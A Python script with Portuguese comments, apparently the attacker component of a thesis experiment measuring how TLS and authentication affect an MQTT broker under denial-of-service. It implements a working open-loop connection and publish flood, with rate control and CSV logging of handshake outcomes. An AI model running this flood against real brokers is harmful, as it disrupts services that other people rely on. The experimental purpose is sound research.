"""Gerador de flood (atacante) em malha aberta.

O atacante dispara tentativas de conexão a uma taxa-alvo fixa, sem esperar o
término da anterior (malha aberta). Esse é um requisito do plano de análise
(seção 7, H3): em malha fechada, cada tentativa com TLS demoraria mais, o
atacante geraria menos tentativas por segundo nos cenários com TLS, e o ataque
ficaria mais fraco justamente onde a H3 mede a sensibilidade ao handshake.

Modos (variável FLOOD_MODE):
  connect  (C1) abre conexões e as mantém abertas e ociosas, consumindo slots e
           memória do broker. Para não crescer sem limite nem esbarrar em
           max_connections / ulimit (o que contaminaria a H3 com esgotamento de
           slots em vez de handshake), há um teto MAX_LIVE de conexões vivas: ao
           atingi-lo, a mais antiga é fechada antes de abrir a próxima.
  publish  (C2) abre conexão, publica uma mensagem e fecha. Sem autenticação
           (s1/s3), publica em FLOOD_TOPIC (tópico sem assinante, para não
           sobrecarregar o assinante legítimo). Com autenticação (s2/s4), o
           atacante não tem usuário: o broker recusa no CONNECT e ele nunca
           publica — reconecta na mesma taxa-alvo, virando um flood de CONNECT
           recusado (decisão do autor).

O atacante NÃO envia credenciais em nenhum cenário (decisão do autor: clientes
não autenticados; é o caso mais favorável à H2, a declarar como limitação).

Janela: sobe junto com os clientes legítimos (início de F1) e fica ocioso até
F3_START_NS; ataca até F3_STOP_NS; depois encerra e grava o CSV. Os dois
instantes são absolutos, no relógio do host (time.time_ns()), calculados pelo
run_scenario.sh — os mesmos instantes das fases.

Concorrência: cada tentativa roda numa thread curta (abre, [publica], mede o
handshake, registra, [fecha]). Um semáforo limita as tentativas simultâneas em
andamento (MAX_INFLIGHT), para o próprio atacante não estourar memória quando o
broker estiver lento. Tentativa barrada pelo semáforo conta como "saturado" e é
um sinal de que o atacante, não o broker, é o gargalo.

Registra cada tentativa em <RUN_ID>_atk.csv (em memória; gravado no fim):
  t_start_ns   início da tentativa (agendado pela taxa-alvo), relógio do host
  t_conn_ns    CONNACK recebido (sucesso) ou fim da tentativa (falha)
  outcome      connected | refused | error | saturated | timeout
  rc           reason code do CONNACK (vazio se não houve CONNACK)
  hs_ms        latência do handshake: t_conn_ns - t_start_ns, em ms
  resumed      com TLS: 1 se a sessão foi retomada, 0 se handshake completo
  detail       mensagem curta de erro, quando houver

A taxa efetiva (conexões abertas por segundo em F3) é a verificação de
manipulação da seção 8 do plano; o summarize_runs.py a compara com a taxa-alvo.
"""
import os
import socket
import ssl
import sys
import threading
import time
from collections import deque

import paho.mqtt.client as mqtt

BROKER_HOST = os.getenv("BROKER_HOST", "broker")
BROKER_PORT = int(os.getenv("BROKER_PORT", "1883"))
RUN_ID = os.getenv("RUN_ID", "teste")
OUT_DIR = os.getenv("OUT_DIR", "/data")

FLOOD_MODE = os.getenv("FLOOD_MODE", "connect")          # connect | publish
TARGET_RATE = float(os.getenv("FLOOD_RATE", "100"))      # tentativas por segundo (alvo)
MAX_LIVE = int(os.getenv("FLOOD_MAX_LIVE", "200"))       # teto de conexões vivas (modo connect)
MAX_INFLIGHT = int(os.getenv("FLOOD_MAX_INFLIGHT", "400"))  # tentativas simultâneas em andamento
CONNECT_TIMEOUT = float(os.getenv("FLOOD_TIMEOUT", "5"))  # s por tentativa
FLOOD_TOPIC = os.getenv("FLOOD_TOPIC", "tcc/flood")
FLOOD_PAYLOAD = os.getenv("FLOOD_PAYLOAD", "x" * int(os.getenv("FLOOD_PAYLOAD_SIZE", "128")))

USE_TLS = os.getenv("USE_TLS", "0") == "1"
CA_CERT = os.getenv("CA_CERT", "/certs/ca.crt")
# O atacante NÃO autentica em nenhum cenário (sem usuário/senha).

F3_START_NS = int(os.getenv("F3_START_NS") or 0)
F3_STOP_NS = int(os.getenv("F3_STOP_NS") or 0)

records = []            # dicts, uma por tentativa; append é atômico
records_lock = threading.Lock()
live = deque()          # conexões vivas no modo connect: (client,)
live_lock = threading.Lock()
inflight = threading.BoundedSemaphore(MAX_INFLIGHT)
stop_flag = threading.Event()
seq_counter = [0]


# Um único contexto TLS para todas as tentativas (decisão de 07/10/2026). Criar
# um contexto por tentativa relia o ca.crt a cada conexão e gastava CPU do
# atacante, sem mudar o trabalho do broker. Compartilhar o contexto NÃO ativa a
# retomada de sessão: o módulo ssl do Python só retoma uma sessão se ela for
# passada explicitamente (parâmetro session=), o que o paho não faz. Cada
# tentativa continua com handshake completo; a coluna "resumed" do CSV confere
# isso por tentativa (esperado: sempre 0).
_TLS_CTX = None


def _tls_context():
    global _TLS_CTX
    if _TLS_CTX is None:
        _TLS_CTX = ssl.create_default_context(cafile=CA_CERT)
    return _TLS_CTX


def _session_resumed(client):
    """1 se a conexão TLS retomou uma sessão anterior, 0 se não; '' sem TLS."""
    if not USE_TLS:
        return ""
    try:
        sock = client.socket()
        return int(bool(sock.session_reused)) if sock is not None else ""
    except Exception:
        return ""


def record(d):
    with records_lock:
        records.append(d)


def close_oldest_if_needed():
    """Mantém no máximo MAX_LIVE conexões vivas, fechando as mais antigas."""
    while True:
        with live_lock:
            if len(live) < MAX_LIVE:
                return
            client = live.popleft()
        try:
            client.disconnect()
            client.loop_stop()
        except Exception:
            pass


def attempt(n):
    """Uma tentativa de conexão em malha aberta. Roda numa thread curta."""
    t_start = time.time_ns()
    got = threading.Event()
    result = {"rc": "", "ok": False}

    def on_connect(client, userdata, flags, reason_code, properties):
        result["rc"] = int(getattr(reason_code, "value", reason_code)) if reason_code is not None else ""
        result["ok"] = not reason_code.is_failure
        got.set()

    cid = f"atk-{n}"
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=cid)
    client.on_connect = on_connect
    if USE_TLS:
        try:
            client.tls_set_context(_tls_context())
        except Exception as e:
            record({"t_start_ns": t_start, "t_conn_ns": time.time_ns(),
                    "outcome": "error", "rc": "", "detail": f"tls_set:{e}"})
            inflight.release()
            return

    outcome, detail, resumed = "error", "", ""
    try:
        client.connect(BROKER_HOST, BROKER_PORT, keepalive=60)
        client.loop_start()
        if got.wait(timeout=CONNECT_TIMEOUT):
            t_conn = time.time_ns()
            resumed = _session_resumed(client)
            if result["ok"]:
                outcome = "connected"
                if FLOOD_MODE == "publish":
                    try:
                        client.publish(FLOOD_TOPIC, FLOOD_PAYLOAD, qos=0)
                    except Exception as e:
                        detail = f"publish:{e}"
            else:
                outcome = "refused"
        else:
            t_conn = time.time_ns()
            outcome = "timeout"
    except (OSError, ssl.SSLError) as e:
        t_conn = time.time_ns()
        # Errno 111 (connection refused) / 104 (reset): o broker cortou a
        # conexão TCP antes do CONNACK. Com allow_anonymous false, é assim que
        # o Mosquitto recusa um cliente sem credenciais -> conta como recusa
        # (mecanismo da H2), não como erro de rede.
        err = getattr(e, "errno", None)
        outcome = "refused" if err in (111, 104) else "error"
        detail = f"{type(e).__name__}:{e}"[:80]

    keep_open = (FLOOD_MODE == "connect" and outcome == "connected")
    if keep_open:
        with live_lock:
            live.append(client)
    else:
        try:
            client.disconnect()
            client.loop_stop()
        except Exception:
            pass

    record({"t_start_ns": t_start, "t_conn_ns": t_conn, "outcome": outcome,
            "rc": result["rc"], "resumed": resumed, "detail": detail})
    inflight.release()


def scheduler():
    """Agenda tentativas à taxa-alvo fixa entre F3_START e F3_STOP."""
    interval = 1.0 / TARGET_RATE
    # espera o início de F3
    while time.time_ns() < F3_START_NS and not stop_flag.is_set():
        time.sleep(min(0.05, max(0.0, (F3_START_NS - time.time_ns()) / 1e9)))
    print(f"[atk] F3: modo={FLOOD_MODE} taxa-alvo={TARGET_RATE}/s "
          f"TLS={int(USE_TLS)} max_live={MAX_LIVE}", flush=True)

    next_t = time.perf_counter()
    while time.time_ns() < F3_STOP_NS and not stop_flag.is_set():
        if FLOOD_MODE == "connect":
            close_oldest_if_needed()
        n = seq_counter[0]
        seq_counter[0] += 1
        if inflight.acquire(blocking=False):
            threading.Thread(target=attempt, args=(n,), daemon=True).start()
        else:
            # atacante saturado: não consegue nem lançar a tentativa no ritmo
            record({"t_start_ns": time.time_ns(), "t_conn_ns": time.time_ns(),
                    "outcome": "saturated", "rc": "", "detail": ""})
        next_t += interval
        wait = next_t - time.perf_counter()
        if wait > 0:
            time.sleep(wait)
        elif wait < -1.0:
            # atrasado mais de 1 s: a máquina não sustenta a taxa; não acumula dívida
            next_t = time.perf_counter()


def main():
    os.makedirs(OUT_DIR, exist_ok=True)
    if not F3_START_NS or not F3_STOP_NS:
        print("[atk] F3_START_NS/F3_STOP_NS não definidos; nada a fazer.", flush=True)
        _write()
        return
    if USE_TLS:
        _tls_context()   # cria o contexto antes de F3, fora da janela do ataque
    sch = threading.Thread(target=scheduler)
    sch.start()
    sch.join()

    # fecha as conexões mantidas vivas
    with live_lock:
        survivors = list(live)
        live.clear()
    for client in survivors:
        try:
            client.disconnect()
            client.loop_stop()
        except Exception:
            pass

    # dá um tempo curto para as threads em andamento registrarem
    time.sleep(1.0)
    _write()


def _write():
    out_path = os.path.join(OUT_DIR, f"{RUN_ID}_atk.csv")
    import csv
    with records_lock:
        rows = list(records)
    rows.sort(key=lambda d: d["t_start_ns"])
    with open(out_path, "w", newline="") as f:
        w = csv.writer(f)
        w.writerow(["t_start_ns", "t_conn_ns", "outcome", "rc", "hs_ms", "resumed", "detail"])
        for d in rows:
            hs_ms = (d["t_conn_ns"] - d["t_start_ns"]) / 1e6
            w.writerow([d["t_start_ns"], d["t_conn_ns"], d["outcome"],
                        d["rc"], f"{hs_ms:.3f}", d.get("resumed", ""), d["detail"]])

    from collections import Counter
    c = Counter(d["outcome"] for d in rows)
    # intensidade efetiva = tentativas que chegaram ao broker (abertas + recusadas)
    reached = [d for d in rows if d["outcome"] in ("connected", "refused")]
    span = 0.0
    if reached:
        span = (max(d["t_start_ns"] for d in reached) - min(d["t_start_ns"] for d in reached)) / 1e9
    eff = len(reached) / span if span else 0.0
    print(f"[atk] tentativas: {dict(c)}", flush=True)
    if USE_TLS:
        n_res = sum(1 for d in rows if d.get("resumed") == 1)
        print(f"[atk] sessões TLS retomadas: {n_res} (esperado: 0)", flush=True)
    print(f"[atk] taxa efetiva (abertas+recusadas): {eff:.1f}/s (alvo {TARGET_RATE}/s) -> {out_path}", flush=True)


if __name__ == "__main__":
    sys.exit(main())
